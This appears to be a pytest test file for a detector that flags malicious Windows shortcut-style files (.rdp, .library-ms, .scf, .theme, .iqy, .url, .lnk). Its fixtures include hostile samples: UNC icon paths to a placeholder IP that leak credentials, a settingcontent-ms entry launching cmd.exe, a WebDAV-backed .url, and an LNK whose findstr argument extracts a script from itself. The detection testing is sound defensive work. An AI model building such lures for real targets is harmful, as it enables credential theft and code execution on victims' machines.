"""Shortcuts and the small Windows files that act like one. Every host is invented."""

from __future__ import annotations

from pathlib import Path

import pytest

from docutracex.parsers import lnk_read, shortcut


def _rules(tmp_path: Path, name: str, body: str | bytes) -> dict[str, str]:
    p = tmp_path / name
    p.write_bytes(body if isinstance(body, bytes) else body.encode("utf-8"))
    return {f["rule"]: f["severity"] for f in shortcut.analyze(p)["findings"]}


RDP = "screen mode id:i:2\r\nfull address:s:{host}\r\ndrivestoredirect:s:{drives}\r\nredirectclipboard:i:1\r\n"

FILES = [
    ("factura.rdp", RDP.format(host="acceso.facturas.example:3389", drives="*"), {"rdp_shares_computer": "high"}),
    ("oficina.rdp", RDP.format(host="srv-ts01", drives="*"), {}),
    ("externo.rdp", RDP.format(host="acceso.facturas.example", drives=""), {"rdp_outside_server": "medium"}),
    ("factura.library-ms", "<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation>"
     "<url>\\\\198.51.100.7\\facturas</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>",
     {"library_remote_location": "high"}),
    ("docs.library-ms", "<libraryDescription><simpleLocation><url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url></simpleLocation>"
     "</libraryDescription>", {}),
    ("pantalla.settingcontent-ms", "<PCSettings><SearchableContent><ApplicationInformation><DeepLink>ms-settings:display</DeepLink>"
     "</ApplicationInformation></SearchableContent></PCSettings>", {}),
    ("ver.settingcontent-ms", "<PCSettings><DeepLink>%windir%\\system32\\cmd.exe /c start calc.exe</DeepLink></PCSettings>", {"settingcontent_command": "high"}),
    ("ver.scf", "[Shell]\r\nCommand=2\r\nIconFile=\\\\198.51.100.7\\i\\a.ico\r\n", {"icon_leaks_credentials": "high"}),
    ("azul.theme", "[Control Panel\\Desktop]\r\nWallpaper=%SystemRoot%\\web\\a.jpg\r\n[boot]\r\nSCRNSAVE.EXE=%SystemRoot%\\system32\\a.scr\r\n", {}),
    ("azul2.theme", "[Theme]\r\nBrandImage=\\\\198.51.100.7\\t\\a.png\r\n[boot]\r\nSCRNSAVE.EXE=C:\\Users\\Public\\a.scr\r\n",
     {"icon_leaks_credentials": "high", "theme_screensaver": "high"}),
    ("visor.appinstaller", '<AppInstaller Uri="https://visor.example/v.appinstaller"><MainPackage Name="Visor" Publisher="CN=Visor" '
     'Uri="https://visor.example/v.msix"/></AppInstaller>', {"app_installer_remote": "medium"}),
    ("datos.iqy", "WEB\r\n1\r\nhttps://facturas.example/q.dat\r\n", {"excel_web_query": "high"}),
    ("lista.iqy", "WEB\r\n1\r\nhttps://empresa.sharepoint.com/_vti_bin/owssvr.dll?XMLDATA=1\r\n", {"excel_web_query": "low"}),
    ("notas.url", "[InternetShortcut]\r\nURL=file:///C:/Users/Ana/notas.txt\r\n", {}),
    ("web.url", "[InternetShortcut]\r\nURL=https://www.visor.example/ayuda\r\n", {}),
    ("ajustes.url", "[InternetShortcut]\r\nURL=ms-settings:display\r\n", {}),
    ("diag.url", "[InternetShortcut]\r\nURL=C:\\Program Files\\Internet Explorer\\iediagcmd.exe\r\nWorkingDirectory=\\\\facturas.example@ssl@443\\DavWWWRoot\\a\r\n",
     {"url_remote_workdir": "high", "url_executable_target": "high"}),
    ("f.url", "[InternetShortcut]\r\nURL=file://198.51.100.7/a/factura.zip\r\n", {"url_remote_file_target": "high", "url_archive_target": "medium"}),
    ("t.url", "[InternetShortcut]\r\nURL=https://azul-uno-dos.trycloudflare.com/a\r\n", {"url_odd_host": "medium"}),
]


@pytest.mark.parametrize(("name", "body", "want"), FILES, ids=[f[0] for f in FILES])
def test_each_file(tmp_path: Path, name: str, body: str, want: dict[str, str]) -> None:
    assert _rules(tmp_path, name, body) == want


CMD = r"C:\Windows\System32\cmd.exe"
LNKS = [
    ("consola", {"target_path": CMD}, {"lnk_lolbin_target": "low"}),
    ("desarrollo", {"target_path": CMD, "arguments": r'/k "C:\Program Files\Kit\vars.bat"'}, {"lnk_lolbin_target": "low"}),
    ("grande", {"target_path": r"C:\Program Files\Visor\visor.exe", "file_size": 9_000_000}, {}),
    ("dav", {"target_path": r"C:\Windows\explorer.exe", "arguments": r"\\facturas.example@80\DavWWWRoot\a"}, {"lnk_remote_target": "high"}),
    ("icono", {"target_path": r"C:\a.txt", "icon": r"\\198.51.100.7\i\a.ico"}, {"lnk_remote_icon": "high"}),
    ("caja", {"target_path": r"C:\a.exe", "description": "Type: Text Document\nSize: 5.23 KB\nDate modified: 01/02/2026 11:23"}, {"lnk_fake_description": "high"}),
]


@pytest.mark.parametrize(("name", "make", "want"), LNKS, ids=[x[0] for x in LNKS])
def test_shortcuts(tmp_path: Path, name: str, make: dict, want: dict[str, str]) -> None:
    assert _rules(tmp_path, f"{name}.lnk", lnk_read.build(**make)) == want


def test_a_shortcut_that_carries_its_payload(tmp_path: Path) -> None:
    got = _rules(tmp_path, "a.lnk", lnk_read.build(target_path=CMD, arguments='/c findstr /b "Zm" factura.lnk > %temp%\\a.js & explorer .'))
    assert got["lnk_reads_itself"] == got["lnk_opens_folder_too"] == got["lnk_lolbin_target"] == "high"
